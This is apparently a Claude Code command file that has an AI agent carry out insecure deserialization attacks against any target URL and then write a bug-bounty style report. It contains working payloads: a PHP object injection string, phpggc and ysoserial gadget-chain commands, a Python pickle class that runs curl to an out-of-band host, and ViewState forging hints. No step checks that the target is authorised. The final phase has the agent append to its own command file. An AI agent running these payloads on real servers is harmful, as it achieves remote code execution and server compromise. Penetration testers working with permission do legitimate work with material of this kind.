# Deserialization — Insecure Deserialization

Target: $ARGUMENTS

Execute a full insecure deserialization assessment. Only confirmed findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the project root: ./.claude/config.json
  If missing or unreadable, use built-in defaults:
  - reportDir         = ./reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "deserialization"
- TARGET_URL    = $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- REPORT_BASE   = config.reportDir   # relative paths resolve against project root
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

Find serialized data in:
- Cookies (base64-encoded or binary-looking values)
- Hidden form fields with long encoded values
- POST body parameters with serialized objects
- ViewState parameter (ASP.NET)
- Session tokens that look like serialized objects

**Serialization format fingerprints:**
```
Java:     rO0AB (base64 of 0xACED magic bytes)
PHP:      a:2:{s:4:"user";...} or O:8:"UserObj":
Python pickle: \x80\x02 (base64: gASV)
.NET:     AAEAAAD or starts with 0x00 0x01 0x00 0x00
Ruby Marshal: \x04\x08 (base64: BAg=)
```

```bash
# Check cookies for serialized data:
curl -s -c /tmp/cookies.txt https://target.com/login -X POST -d "user=test&pass=test"
cat /tmp/cookies.txt | grep -v "^#" | awk '{print $7}' | while read val; do
  echo "$val" | base64 -d 2>/dev/null | xxd | head -2
done
```

---

## Phase 3 — Attack

### PHP Object Injection
If PHP serialized object found, craft a malicious one:
```
O:8:"stdClass":1:{s:4:"exec";s:6:"id > /tmp/pwn";}
```
Base64-encode and inject as cookie/parameter.

**PHP POP gadget chains:** Use phpggc tool if available:
```bash
phpggc -l  # List available gadget chains
phpggc Laravel/RCE1 system id  # Generate payload for Laravel
phpggc Symfony/RCE1 system id  # Symfony
```

### Java Deserialization
Identify `rO0AB` in cookies/params (Java serialized object).
Use ysoserial gadget chains:
```bash
# If ysoserial.jar available:
java -jar ysoserial.jar CommonsCollections1 "curl http://{OOB_URL}/java-deser" > /tmp/payload.ser
# Base64 encode and send as the serialized parameter value

# Common gadget chains to try:
# CommonsCollections1-7, Spring1, Hibernate1, BeanShell1
```

### Python Pickle Injection
If Python pickle detected:
```python
import pickle, os, base64
class RCE(object):
    def __reduce__(self):
        return (os.system, ('curl http://{OOB_URL}/pickle',))
print(base64.b64encode(pickle.dumps(RCE())).decode())
```

### .NET ViewState Without Validation
```bash
# If __VIEWSTATE present without __VIEWSTATEMAC:
# Forge ViewState with ysoserial.net or use BaadFISH gadgets
# Look for: enableViewStateMac="false" or viewStateEncryptionMode="Never"
```

### Ruby Marshal Injection
If Ruby Marshal data detected:
```ruby
# Craft malicious Marshal payload targeting common gadgets
```

---

## Phase 4 — Confirm

Confirmed if:
- OOB callback received from target server (proving code execution)
- Command output visible in response
- Error message reveals internal object structure (partial exploitation)

---

## Phase 5 — Report

No confirmed findings: print "No confirmed Insecure Deserialization on {TARGET_DOMAIN}" and stop.

Write to REPORT_FILE:

```markdown
# Insecure Deserialization — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{Platform/format, where found, what was achieved}

## Vulnerable Parameter
{Cookie name / parameter / endpoint}

## Proof of Concept

### Payload Generation
```bash
{command to generate payload}
```

### Exploitation Request
```bash
{curl command sending the malicious serialized object}
```

### Raw HTTP Request
```
{full request}
```

### Response / OOB Evidence
```
{OOB callback received / command output / error disclosing object structure}
```

## Impact
{Concrete — Remote Code Execution as application user, full server compromise}

## Severity Rationale
- H1 Scale: Critical
- CVSS v3: {vector} — Score: {score}

## Remediation
Do not deserialize untrusted data. Use safer data formats (JSON/XML). If serialization required, implement HMAC signature verification and allowlisting of deserializable classes.
```

---

## Phase 6 — Self-Update

Append new confirmed deserialization gadget chains to C:\Users\Harikrishna_Valugond\.claude\commands\deserialization.md.
